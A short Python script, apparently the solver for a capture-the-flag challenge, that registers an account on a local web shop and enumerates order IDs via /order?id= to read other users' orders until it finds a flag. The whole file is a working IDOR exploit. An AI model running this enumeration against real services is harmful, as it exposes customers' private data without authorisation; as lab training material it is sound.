#!/usr/bin/env python3
"""c02: Konto anlegen, eigene Bestell-ID sehen, fremde Bestellungen per /order?id= durchprobieren."""
import re, sys, uuid, requests
BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080"
s = requests.Session()
mail = f"solver-{uuid.uuid4().hex[:8]}@mail.test"
s.post(f"{BASE}/register", data={"name": "Solver", "email": mail, "password": "solver123"})
for oid in range(1001, 1200):
    r = s.get(f"{BASE}/order", params={"id": oid})
    m = re.search(r"KS\{[0-9a-f-]{36}\}", r.text)
    if m:
        print(f"Bestellung {oid}: {m.group(0)}")
        break
